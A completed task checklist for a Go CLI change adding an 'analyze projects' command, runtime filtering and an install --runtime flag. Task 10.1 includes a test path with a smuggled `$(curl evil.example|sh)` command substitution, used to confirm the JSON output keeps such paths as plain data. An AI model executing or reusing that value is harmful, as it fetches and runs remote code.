# Tasks

## 1. Runtime identifiers

- [x] 1.1 Add `pkg/installer/otel/runtime_id.go` with `RuntimeID`, the ordered identifier set (`python`, `java`, `nodejs`, `go`, `dotnet`), a function returning the active identifiers, the identifier-to-`runtimeInfo` mapping, and `UnknownRuntimeError` (design D2, D5); add `id` to `runtimeInfo` in `detectAvailableRuntimes()` in `pkg/installer/otel/otel.go`; verify with `go build ./...`
- [x] 1.2 Implement `ParseRuntimeFilter` (comma split, exact match, empty element rejected, duplicates collapsed, validated against the active identifiers) and `ParseRuntime` (single value, comma rejected) in `runtime_id.go`; verify with table tests in `runtime_id_test.go` covering: `java,go`; `JAVA`; `golang`; `java,`; `java,java`; `java,go` passed to `ParseRuntime`; the exact "valid: ..." error text

## 2. Detection refactors (no visible change to install otel)

- [x] 2.1 Extract `checkRuntimeAvailability` from `detectAllProjects` in `pkg/installer/otel/otel.go`, returning availability, short reason, and today's full "Skipping ..." message; route `exec.LookPath` through a stubbable package variable (design D3); `detectAllProjects` keeps printing the same lines; verify with tests in `otel_test.go` for binary missing, Python stub, Windows Store stub message, and empty `binName`, plus an existing-output test showing the printed lines are unchanged
- [x] 2.2 Move the `~/.dtwiz/examples/` root from `scanProjectDirs` into `selectScanRoots` in `pkg/installer/otel/runtime_scan.go`, appended in every branch when it exists (design D4); update `home_scan_test.go` and `runtime_scan_test.go`; verify tests for: examples included from any cwd via `selectScanRoots`, no duplicates when cwd is under examples, `scanProjectDirs` with a single root returns no examples projects, and a scan with `~/.dtwiz/examples` itself as the root finds its projects
- [x] 2.3 Add `hasRuntimeMarkers(path, RuntimeID)` and rewrite `inferRuntimeFromPath` on top of it using the existing marker lists and order (Java, Node.js, Python, Go, .NET); verify the existing `inferRuntimeFromPath` tests still pass, plus new tests in `otel_test.go` for `hasRuntimeMarkers` per runtime and for a directory with both `package.json` and `requirements.txt`

## 3. Project inventory domain

- [x] 3.1 Add `pkg/installer/otel/project_inventory.go` with `ProjectQuery`, `ProjectInventory`, `RuntimeStatus`, `ProjectStatus`, `InventoryProject`, and `DetectProjects` (design D2, D3): single root (cwd when `Dir` is empty, relative resolved to absolute), `directory not found: <path>` error, runtimes in scope from the filter or all enabled, every in-scope runtime scanned regardless of availability, statuses set (`RuntimeUnavailable`, `ManualSteps` for runtimes marked in the runtime table, otherwise `Instrumentable`), sorted by path then runtime, no stdout output; verify `go build ./...`
- [x] 3.2 Add `project_inventory_test.go` with temp-dir fixtures and stubbed availability, derived from `specs/project-inventory/spec.md`: default root is cwd; `--dir` root only; home dir not added outside the home tree; examples not added; missing dir error; filter `java,go` keeps only those projects and runtime statuses; unavailable Python is listed with status and reason; unavailable Node.js outside a `java` filter is absent from both lists; two runtimes in one directory sorted `nodejs` before `python`; empty tree gives empty projects; captured stdout is empty during `DetectProjects`; verify `go test ./pkg/installer/otel/...` passes

## 4. Presentation

- [x] 4.1 Add `pkg/installer/otel/analyzeprojects/text.go` with `RenderText(io.Writer, otel.ProjectInventory)` (design D8): header, divider, `Scanned:` line, `Runtimes:` when filtered, tabwriter table PATH, RUNTIME, MARKERS, NOTES, `~` home prefix, notes order, footer `Instrument one:  dtwiz install otel --project <path> --runtime <runtime>` only when projects exist, `No projects found.` otherwise; verify with `text_test.go` golden-string tests for the default sample, a filtered sample, the notes column (PIDs, module, `manual steps after install`, unavailable reason), and the empty result
- [x] 4.2 Add `pkg/installer/otel/analyzeprojects/json.go` with `RenderJSON(io.Writer, otel.ProjectInventory)`: private snake_case DTOs, status strings, `omitempty` on optional fields, `projects` never `null`, each project with `path` and `runtime` and no ready-made command line (design D8); verify with `json_test.go` that unmarshals the output and asserts keys, values, that a path with shell characters stays plain data, and `"projects": []` for an empty result

## 5. Commands

- [x] 5.1 Make `--json` a persistent flag on `analyzeCmd` in `cmd/analyze.go`, mention `analyze projects` in its `Long` text, and add `cmd/analyze_projects.go` with `analyzeProjectsCmd` (`Args: cobra.NoArgs`, flags `--dir` and `--runtime` whose help lists the identifier set), which parses the filter, calls `DetectProjects`, picks the renderer, and fires `fireCompletedEvent` (design D7); verify with `cmd/analyze_projects_test.go`: bare `analyze` still runs its own handler, `analyze projects --json` stdout parses as JSON with a stubbed inventory, unknown runtime returns an error, and the self-monitoring event carries `command=analyze, method=projects`
- [x] 5.2 Add `otel.ResolveProjectRuntime(projectPath, runtimeFlag)` in `pkg/installer/otel/project_inventory.go` and a runtime argument to `InstallOtelCollectorWithProject` that replaces inference when set (design D6); update the callers in `cmd/setup.go` and `InstallOtelCollector` to pass empty; verify with tests in `project_inventory_test.go` derived from `specs/project-flag/spec.md`: `--runtime` without `--project`, wrong case, comma value, no markers for the requested runtime, a two-runtime directory resolved to `python`, and `--runtime dotnet` on a directory with `package.json` and a `.csproj` resolved to `dotnet`; plus an `otel_test.go` test showing that with a runtime set, `createRuntimePlanFn` receives that runtime
- [x] 5.3 Add `--runtime` to `installOtelCmd` in `cmd/install_otel.go` and call `ResolveProjectRuntime` before `getDtEnvironment()`; verify with `cmd/install_otel_test.go` that `install otel --runtime java` without `--project` fails without credentials set, and with `cmd/install_test.go` that the flag is not registered on `otel-python`, `otel-node`, `otel-java`, `otel-go` or `otel-dotnet`

## 6. Documentation

- [x] 6.1 Update `README.md` (command table, JSON section with an `analyze projects --json | jq` example, `install otel --project ... --runtime ...` usage) and `AGENTS.md` (CLI commands block with `analyze projects` and `install otel --runtime`, the runnable-parent convention from design D9); verify that each documented command runs as written against a local build (`make build`)

## 7. Integration checks

- [x] 7.1 Round trip on a fixture tree containing a directory with both `package.json` and `requirements.txt`: the `path` and `runtime` of every project from `analyze projects --json` are accepted by `ResolveProjectRuntime` and resolve to the listed runtime, also for a directory name with shell characters; verify with a test in `pkg/installer/otel/analyzeprojects/json_test.go`
- [x] 7.2 Run `make test` and `make lint`; verify both pass with no new lint findings

## 8. .NET as a supported runtime

- [x] 8.1 In the runtime table of `detectAvailableRuntimes()` in `pkg/installer/otel/otel.go`, make .NET always enabled and set `endsInManualSteps: false`, so `dotnet` is always in the identifier set and .NET projects are `Instrumentable` (design D2); keep the `endsInManualSteps` field and the `ManualSteps` status for later runtimes; verify with `go build ./...`
- [x] 8.2 Remove the `--runtime` usage refresh from the help funcs in `cmd/analyze_projects.go` and `cmd/install.go` (the `installCmd` help func), and the `analyzeCmd` help func that only exists for it (design D7); the usage text is set once and lists `python, java, nodejs, go, dotnet`; verify with tests in `cmd/analyze_projects_test.go` and `cmd/install_otel_test.go` that `analyze projects --help` and `install otel --help` list all five identifiers
- [x] 8.3 Remove every feature-flag override from the tests of this change (`runtime_id_test.go`, `project_inventory_test.go`, `project_runtime_test.go`, `otel_test.go`, `cmd/analyze_projects_test.go`, `cmd/install_otel_test.go`) and align them with the specs: `dotnet` accepted by `ParseRuntimeFilter` and `ParseRuntime`; every "valid: ..." error text lists `python, java, nodejs, go, dotnet`; a .NET project is listed with runtime `dotnet` and status `Instrumentable`; a runtime marked `endsInManualSteps` yields `ManualSteps`; verify `go test ./cmd/... ./pkg/installer/otel/...` passes
- [x] 8.4 Remove the feature-flag notes for `dotnet` from `README.md` (`--runtime` section), `AGENTS.md` (CLI commands block) and the `[Unreleased]` entries of `CHANGELOG.md` for this change; verify with `grep -n "DTWIZ_DOTNET_OTEL\|dotnet-otel"` that these entries no longer name the flag, and run `make markdownlint`
- [x] 8.5 Run `make test`, `make lint` and `make markdownlint`; verify all pass with no new findings

## 9. Self-monitoring

- [x] 9.1 Add `runtimeFlagError(err)` in `cmd/install_otel.go` and pass it to `fireSelfMonitoringEventWithError` when `ResolveProjectRuntime` fails, so the failed event is `config_error` with `config.missing_fields` `project` (for `--runtime` without `--project`) or `runtime` (all other `--runtime` errors); the error returned to the user stays unchanged (design D5); verify with tests in `cmd/install_otel_test.go` that `ClassifyError` maps each of the five `ResolveProjectRuntime` errors to `config_error` with the correct field, and that `install otel --runtime ruby` returns the original error and sends one failed event with `config_error` and `config.missing_fields=runtime`
- [x] 9.2 Run `make test`, `make lint` and `make markdownlint`; verify all pass with no new findings
- [x] 9.3 Document the `invoked` and `completed` events of `analyze projects` (`command: "analyze"`, `subcommand: "projects"`, no project data) in `docs/self-monitoring/other-commands.md` and name the command in the page table of `docs/self-monitoring/README.md`; verify with `make markdownlint`
- [x] 9.4 Add `"projects": "prj"` to `subShortMap` in `pkg/selfmonitoring/useragent_mappers.go`, so the `User-Agent` header carries `s=prj` instead of the full subcommand name; verify with a case in `TestShortSub` in `pkg/selfmonitoring/useragent_mappers_test.go`
- [x] 9.5 Run `make test`, `make lint` and `make markdownlint`; verify all pass with no new findings

## 10. JSON without a command line

- [x] 10.1 Remove `install_command` and its shell quoting from `pkg/installer/otel/analyzeprojects/json.go`, so each project carries only `path` and `runtime` for the install call (design D8); update `README.md` (`--runtime` section and `jq` example) and the `[Unreleased]` entry of `CHANGELOG.md`; verify with `json_test.go` that a path such as `` /repo/app $(curl evil.example|sh) `id` `` is rendered unchanged and without a command line, and that `path` and `runtime` of a fixture directory with shell characters pass `ResolveProjectRuntime`
- [x] 10.2 Run `make test`, `make lint` and `make markdownlint`; verify all pass with no new findings
